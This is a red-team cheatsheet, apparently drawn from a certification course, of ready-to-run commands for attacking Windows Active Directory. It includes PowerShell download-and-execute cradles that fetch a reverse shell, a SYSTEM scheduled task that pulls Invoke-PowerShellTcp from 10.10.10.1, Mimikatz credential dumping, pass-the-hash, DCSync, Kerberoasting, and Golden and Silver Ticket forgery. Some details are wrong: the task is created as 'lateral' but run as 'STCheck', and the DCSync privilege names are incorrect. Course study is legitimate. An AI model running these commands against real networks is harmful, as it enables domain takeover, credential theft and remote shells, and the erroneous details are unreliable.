# CRTA Commands & Functions Cheatsheet
> Extracted from: *Certified Red Team Analyst - CyberWarfare*

---

## 1. Passive Reconnaissance

### WHOIS
```bash
whois <your_target>
```

---

## 2. Active Reconnaissance / Host Discovery

### NetDiscover
```bash
netdiscover -i <interface> -r <IP address CIDR format>
```

### Nmap TCP Full Scan (Connect Scan)
```bash
nmap -sT <Target>
```

### Nmap Service Version Detection (Banner Grabbing)
```bash
nmap -sV <target>
```

---

## 3. Internal Infrastructure PowerShell Module Loading & Cradles

### Invoke a PowerShell Module
```powershell
Import-Module <Module_Name.ps1>
```

### Dot Sourcing a Script
```powershell
. .\<Script_Name>.ps1
```

### PowerShell In-Memory Download & Execute Cradles
```powershell
# Method 1 Invoke-WebRequest
iex (iwr 'http://192.168.2.2/file.ps1')

# Method 2 WebRequest + StreamReader
$down = [System.NET.WebRequest]::Create("http://192.168.2.2/file.ps1")
$read = $down.GetResponse()
IEX ([System.IO.StreamReader]($read.GetResponseStream())).ReadToEnd()

# Method 3 COM Object (XMLHTTP)
$file = New-Object -ComObject Msxml2.XMLHTTP
$file.open('GET','http://192.168.2.2/file.ps1',$false)
$file.send()
iex $file.responseText

# Method 4 WebClient
iex (New-Object Net.WebClient).DownloadString('https://192.168.2.2/reverse.ps1')

# Method 5 InternetExplorer COM
$ie = New-Object -ComObject InternetExplorer.Application
$ie.visible = $False
$ie.navigate('http://192.168.2.2/reverse.ps1')
sleep 5
$response = $ie.Document.body.innerHTML
$ie.quit()
iex $response
```

---

## 4. Domain Enumeration (PowerView)

> Tool: [PowerView.ps1](https://github.com/PowerShellMafia/PowerSploit/blob/master/Recon/PowerView.ps1)

### Domain Info
```powershell
Get-NetDomain
Get-NetDomain –Domain cyberwarfare.corp
Get-NetDomainController –Domain cyberwarfare.corp
Get-DomainSID
```

### Users
```powershell
Get-NetUser
Get-NetUser –UserName emp1
```

### Computers
```powershell
Get-NetComputer
Get-NetComputer –FullData
Get-NetComputer –OperatingSystem "Windows Server 2016 Standard"
```

### Groups
```powershell
Get-NetGroup
Get-NetGroup –FullData
Get-NetGroup –Domain cyberwarfare.corp
Get-NetGroupMember –GroupName "Domain Admins" -verbose
Get-NetLocalGroup –ComputerName DC-01 -ListGroups
```

### ACL Enumeration
```powershell
Get-ObjectAcl -SamAccountName <Domain_User> –ResolveGUIDs
Invoke-ACLScanner –ResolveGUIDs
```

### Domain Trusts & Forest
```powershell
Get-NetDomainTrust –Domain cyberwarfare.corp
Get-NetDomainTrust
Get-NetForestDomain –Verbose
Get-NetForest -Verbose
```

### Find Local Admin Access
```powershell
Find-LocalAdminAccess -Verbose
```

### Admin Session Hunting
```powershell
# Find where Domain Admins have sessions
Invoke-UserHunter
```

---

## 5. Local Privilege Escalation (PowerUP)

> Tool: [PowerUP.ps1](https://github.com/PowerShellMafia/PowerSploit/tree/master/Privesc)

```powershell
. .\PowerUP.ps1
Invoke-AllChecks –Verbose
Get-ModifiableService -Verbose
Get-ServiceUnquoted -Verbose
```

---

## 6. Kerberoasting

```powershell
# Find service accounts (SPNs)
Get-NetUser –SPN

# Request TGS (service ticket)
Request-SPNTicket

# Check tickets in memory
klist

# Export tickets with Mimikatz
Invoke-Mimikatz -Command '"kerberos::list /export"'
```

```bash
# Crack the service account password offline
python.exe .\tgsrepcrack.py .\passwords.txt '.\Ticket.kirbi'
```

---

## 7. Lateral Movement PowerShell Remoting

```powershell
# Enable PSRemoting (as Administrator)
Enable-PSRemoting -SkipNetworkProfileCheck -Verbose -Force

# Create remote session
$session = New-PSSession –Computername Windows-Server

# Execute commands remotely
Invoke-Command –Session $session –ScriptBlock { Whoami; hostname }

# Enter interactive remote session
Enter-PSSession –Session $session -verbose
```

---

## 8. Credential Dumping Invoke-Mimikatz

```powershell
# Dump credentials from local machine
Invoke-Mimikatz -DumpCreds -Verbose

# Dump credentials from multiple remote machines
Invoke-Mimikatz –DumpCreds –ComputerName @("comp1","comp2")

# Pass-the-Hash attack
Invoke-Mimikatz -Command '"sekurlsa::pth /user:Administrator /domain:cyberwarfare.corp /hash:<HASH> /run:powershell.exe"'
```

---

## 9. DCSync Attack

> Requires: `Get-ReplicationChanges`, `Get-ReplicationChangesAll`, or `Get-ReplicationChanges-in-a-filtered-set` privileges

```powershell
# Dump krbtgt hash via DCSync
Invoke-Mimikatz -Command '"lsadump::dcsync /user:cyberwarfare\krbtgt"'

# Dump machine account hash (for Silver Ticket)
Invoke-Mimikatz -Command '"lsadump::dcsync /user:cyberwarfare\enterprise-dc$"'
```

---

## 10. Unconstrained Delegation Abuse

```powershell
# Find computers with Unconstrained Delegation
Get-NetComputer –unconstrained -verbose

# Export Domain Admin TGT from memory
Invoke-Mimikatz –Command '"sekurlsa::tickets /export"'

# Re-inject the ticket (Pass-the-Ticket)
Invoke-Mimikatz –Command '"kerberos::ptt ticket.kirbi"'

# Then run DCSync
Invoke-Mimikatz -Command '"lsadump::dcsync /user:cyberwarfare\krbtgt"'
```

---

## 11. Golden Ticket Attack

```powershell
# Step 1 Get krbtgt hash
Invoke-Mimikatz -Command '"lsadump::dcsync /user:cyberwarfare\krbtgt"'

# Step 2 Get Domain SID
whoami /all

# Step 3 Forge Golden Ticket
Invoke-Mimikatz -Command '"kerberos::golden /User:Administrator /domain:cyberwarfare.corp /sid:S-1-5-21-xxxxx-yyyyy-xxxxx /krbtgt:<HASH> /startoffset:0 /endin:600 /renewmax:10080 /ptt"'
```

### Golden Ticket Parameters

| Parameter | Explanation |
|---|---|
| `kerberos::golden` | Module name |
| `/User:Administrator` | Username for which the TGT is generated |
| `/domain:cyberwarfare.corp` | Current Domain FQDN |
| `/sid:xxx` | SID value of the domain |
| `/krbtgt:yyyyy` | krbtgt account hash |
| `/ptt` | Inject ticket into current session (memory) |
| `/ticket` | Save ticket in `.kirbi` format |
| `/startoffset:0` | Set ticket time to current |
| `/endin:600` | 600 sec validity (default: 10 years) |
| `/renewmax:10080` | 7 days max renewal |

---

## 12. Silver Ticket Attack

```powershell
# Step 1 Get machine/service account hash
Invoke-Mimikatz -Command '"lsadump::dcsync /user:cyberwarfare\enterprise-dc$"'

# Step 2 Get Domain SID
whoami /all

# Step 3 Forge Silver Ticket (CIFS service example)
Invoke-Mimikatz -Command '"kerberos::golden /User:Administrator /domain:cyberwarfare.corp /sid:S-1-5-21-yyyyyyyy-zzzzzzzzzz-xxxxxx /target:enterprise-dc.cyberwarfare.corp /service:cifs /rc4:<HASH> /id:500 /groups:512 /startoffset:0 /endin:600 /renewmax:10080 /ptt"'
```

### Silver Ticket Parameters

| Parameter | Explanation |
|---|---|
| `kerberos::golden` | Module name |
| `/User:Administrator` | Username for which the TGT is generated |
| `/domain:cyberwarfare.corp` | Current Domain FQDN |
| `/sid:xxx` | SID value of the domain |
| `/target:enterprise-dc.cyberwarfare.corp` | Target Server FQDN |
| `/service:cifs` | SPN name for TGS creation |
| `/ptt` | Inject ticket into current session |
| `/startoffset:0` | Set ticket time to current |
| `/endin:600` | 600 sec validity |
| `/renewmax:10080` | 7 days max renewal |

---

## 13. Command Execution via Silver Ticket (HOST Service)

```powershell
# Forge Silver Ticket for HOST service
Invoke-Mimikatz -Command '"kerberos::golden /User:Administrator /domain:cyberwarfare.corp /sid:S-1-5-21-xxxxxx-yyyy-zzzzz /target:enterprise-dc.cyberwarfare.corp /service:HOST /rc4:<HASH> /id:500 /groups:512 /startoffset:0 /endin:600 /renewmax:10080 /ptt"'
```

```bash
# Create a scheduled task on the remote server
schtasks /create /S enterprise-dc.cyberwarfare.corp /SC Weekly /RU "NT Authority\SYSTEM" /TN "lateral" /TR "powershell.exe -c 'iex (New-Object Net.WebClient).DownloadString(''http://10.10.10.1:8000/Invoke-PowerShellTcp.ps1'')'"

# Run the scheduled task
schtasks /Run /S enterprise-dc.cyberwarfare.corp /TN "STCheck"
```

---

## Tools Reference

| Tool | Purpose |
|---|---|
| PowerView.ps1 | AD Enumeration (Get-NetDomain, Get-NetUser, etc.) |
| PowerUP.ps1 | Local Privilege Escalation checks |
| Invoke-Mimikatz.ps1 | Credential dumping, Pass-the-Hash/Ticket, ticket forging |
| tgsrepcrack.py | Offline Kerberoasting cracking |
| netcat / nc | Reverse/Bind shells, port scanning |
| nmap | Host discovery, port scanning, service detection |
| netdiscover | ARP-based host discovery |
